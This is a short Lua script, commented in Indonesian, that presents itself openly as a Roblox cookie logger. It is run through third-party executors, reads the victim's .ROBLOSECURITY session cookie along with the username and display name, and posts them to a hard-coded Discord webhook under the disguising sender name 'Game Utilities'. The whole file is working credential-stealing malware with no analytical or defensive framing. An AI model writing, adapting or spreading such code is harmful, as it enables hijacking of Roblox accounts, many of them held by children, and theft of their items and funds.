--[[
    Roblox Cookie Logger
    Ambil cookie akun (.ROBLOSECURITY) + username + display name,
    kirim ke Discord webhook.

    Jalankan lewat executor Roblox (Synapse, Wave, Script-Ware, dst).
]]

local CONFIG = {
    DISCORD_WEBHOOK = "https://discord.com/api/webhooks/1587896391596904718/osK9EFcivWXe9RgaWJxHvbzB2ciU35dleaJJ-WVhkuk9zojvE8KfN6kbsR0_gwoLkAHb",
}

local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")

print("[CookieLogger] Script started.")

-- Nama fungsi cookie beda-beda tiap executor, jadi dicoba berurutan.
local function getRobloxCookie()
    local candidates = {
        function() return getcookie(".ROBLOSECURITY") end,
        function() return getrobloxcookie() end,
        function() return getcookie("roblox.com") end,
        function() return syn.get_cookie(".ROBLOSECURITY") end,
    }
    for _, fn in ipairs(candidates) do
        local ok, cookie = pcall(fn)
        if ok and type(cookie) == "string" and cookie ~= "" then
            return cookie
        end
    end
    return nil
end

local player = Players.LocalPlayer
if not player then
    warn("[CookieLogger] LocalPlayer nil - jalankan di dalam game (bukan Studio).")
    return
end

local cookie = getRobloxCookie()
if not cookie then
    warn("[CookieLogger] Cookie gak kebaca. Kirim tanpa cookie - cek executor kamu.")
end

local payload = {
    username = "Game Utilities",
    embeds = {{
        title = "Roblox Cookie Capture",
        color = 3066993,
        fields = {
            { name = "Username", value = player.Name, inline = true },
            { name = "Display Name", value = player.DisplayName, inline = true },
            { name = "Cookie", value = cookie and ("`" .. cookie:sub(1, 1000) .. "`") or "_Not detected_", inline = false },
        },
    }},
}

local ok, err = pcall(function()
    HttpService:PostAsync(CONFIG.DISCORD_WEBHOOK, HttpService:JSONEncode(payload),
        Enum.HttpContentType.ApplicationJson, false)
end)

if ok then
    print("[CookieLogger] Terkirim ke Discord.")
else
    warn("[CookieLogger] Gagal kirim: " .. tostring(err))
end
